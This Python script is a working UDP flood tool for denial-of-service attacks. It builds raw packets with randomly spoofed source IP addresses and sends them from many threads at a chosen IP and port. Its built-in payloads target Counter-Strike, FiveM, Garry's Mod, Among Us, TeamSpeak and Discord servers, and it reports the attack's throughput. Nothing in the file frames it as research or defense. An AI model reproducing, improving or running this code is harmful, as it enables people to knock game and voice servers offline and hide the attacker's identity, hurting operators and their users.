import socket
import struct
import random
import threading
import time
import sys
from colorama import init, Fore

init(autoreset=True)

lock = threading.Lock()
stop_event = threading.Event()

stats = {
    "packets": 0,
    "bytes": 0
}

sleeptime = 100

packet_data_map = {
    "cs16": b"\xff\xff\xff\xff\x67\x65\x74\x63\x68\x61\x6c\x6c\x65\x6e\x67\x65\x20\x73\x74\x65\x61\x6d\x0a",
    "fivem": b"\xff\xff\xff\xff\x67\x65\x74\x69\x6e\x66\x6f\x20\x78\x78\x78",
    "fivem2": b"token=df96af03-c2fc-4c29-919a-2605aa70b1f8&guid=7656119804806015",
    "gmod": b"\xff\xff\xff\xff\x71\x96\x9e\x53\x05\x30\x30\x30\x30\x30\x30\x30\x30\x30\x30\x00",
    "csgo": b"\xff\xff\xff\xff\x71\x63\x6f\x6e\x6e\x65\x63\x74\x30\x78\x30\x30\x30\x30\x30\x30\x30\x30\x00",
    "ts3": b"\x54\x53\x33\x49\x4e\x49\x54\x31\x00\x65\x00\x00\x88\x0c\x26\x87\xdd\x00\x5d\x36\xdb\xe3\xae\xa9\xc3\x8d\x00\x00\x00\x00\x00\x00\x00\x00",
    "amongus": b"\xe3\x54\x0a\x4f\x6e\x6c\x69\x6e\x65\x47\x61\x6d\x65",
    "source": b"\xff\xff\xff\xff\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79\x00",
    "discord1": b"\x13\x37\xca\xfe\x01\x00\x00\x00",
    "discord2": b"\x94\x00\xb0\x1a\xef\x69\xa8\xa1\x59\x69\xba\xc5\x08\x00\x45\x00\x00\x43\xf0\x12\x00\x00\x80\x11\x00\x00\xc0\xa8\x64\x02\xb9\x29\x8e\x31\xc2\x30\xc3\x51\x00\x2f\x6c\x46\x90\xf8\x5f\x1b\x8e\xf5\x56\x8f\x00\x05\xe1\x26\x96\xa9\xde\xe8\x84\xba\x65\x38\x70\x68\xf5\x70\x0e\x12\xe2\x54\x20\xe0\x7f\x49\x0d\x9e\x44\x89\xec\x4b\x7f",
}

def checksum(data):
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + (data[i+1] if i+1 < len(data) else 0)
        s += w
    s = (s >> 16) + (s & 0xffff)
    s += (s >> 16)
    return ~s & 0xffff

def udp_checksum(src_ip, dst_ip, udp_header, data):
    pseudo = struct.pack('!4s4sBBH',
                         socket.inet_aton(src_ip),
                         socket.inet_aton(dst_ip),
                         0, socket.IPPROTO_UDP,
                         len(udp_header) + len(data))
    return checksum(pseudo + udp_header + data)

def generate_src_ip():
    return f"{random.randint(1, 254)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"

def format_bytes(size):
    for unit in ['B', 'KB', 'MB', 'GB']:
        if size < 1024:
            return f"{size:.1f} {unit}"
        size /= 1024
    return f"{size:.1f} TB"

def flood_thread(target_ip, target_port, payload, maxpps):
    global sleeptime
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except PermissionError:
        print(Fore.RED + "Run this script as root/admin.")
        stop_event.set()
        return

    while not stop_event.is_set():
        src_ip = generate_src_ip()
        ip_id = random.randint(0, 65535)
        sport = random.randint(1024, 65535)
        dport = target_port

        ip_header = struct.pack('!BBHHHBBH4s4s',
                                0x45, 0, 20 + 8 + len(payload), ip_id, 0, 64,
                                socket.IPPROTO_UDP, 0,
                                socket.inet_aton(src_ip),
                                socket.inet_aton(target_ip))
        ip_checksum = checksum(ip_header)
        ip_header = struct.pack('!BBHHHBBH4s4s',
                                0x45, 0, 20 + 8 + len(payload), ip_id, 0, 64,
                                socket.IPPROTO_UDP, ip_checksum,
                                socket.inet_aton(src_ip),
                                socket.inet_aton(target_ip))

        udp_header = struct.pack('!HHHH', sport, dport, 8 + len(payload), 0)
        udp_check = udp_checksum(src_ip, target_ip, udp_header, payload)
        udp_header = struct.pack('!HHHH', sport, dport, 8 + len(payload), udp_check)

        packet = ip_header + udp_header + payload

        try:
            s.sendto(packet, (target_ip, 0))
        except Exception:
            pass

        with lock:
            stats["packets"] += 1
            stats["bytes"] += len(packet)

        if maxpps > 0 and stats["packets"] > maxpps:
            time.sleep(sleeptime / 1_000_000)

def monitor_pps(limit):
    global sleeptime
    last_packets = 0
    last_bytes = 0
    while not stop_event.is_set():
        time.sleep(1)
        with lock:
            current_packets = stats["packets"]
            current_bytes = stats["bytes"]

        pps = current_packets - last_packets
        bps = current_bytes - last_bytes

        last_packets = current_packets
        last_bytes = current_bytes

        print(
            f"{Fore.YELLOW}Packets/s: {pps:<7}  "
            f"{Fore.GREEN}Speed: {format_bytes(bps)}/s  "
            f"{Fore.CYAN}Total: {current_packets} pkts, {format_bytes(current_bytes)}"
        )

if __name__ == "__main__":
    if len(sys.argv) != 7:
        print(Fore.RED + "Usage: python udp_sender.py <target_ip> <target_port> <threads> <maxpps> <duration> <packet_type>")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = int(sys.argv[2])
    threads = int(sys.argv[3])
    maxpps = int(sys.argv[4])
    duration = int(sys.argv[5])
    packet_type = sys.argv[6].lower()

    payload = packet_data_map.get(packet_type, packet_data_map.get("cs16"))

    print(Fore.CYAN + f"Starting flood to {target_ip}:{target_port} with {packet_type.upper()} packets for {duration} seconds...")

    thread_list = []
    for i in range(threads):
        t = threading.Thread(target=flood_thread, args=(target_ip, target_port, payload, maxpps))
        t.daemon = True
        t.start()
        thread_list.append(t)

    monitor_thread = threading.Thread(target=monitor_pps, args=(maxpps,))
    monitor_thread.daemon = True
    monitor_thread.start()

    time.sleep(duration)
    stop_event.set()

    for t in thread_list:
        t.join(timeout=1)
    monitor_thread.join(timeout=1)

    print(Fore.MAGENTA + "Attack finished.")
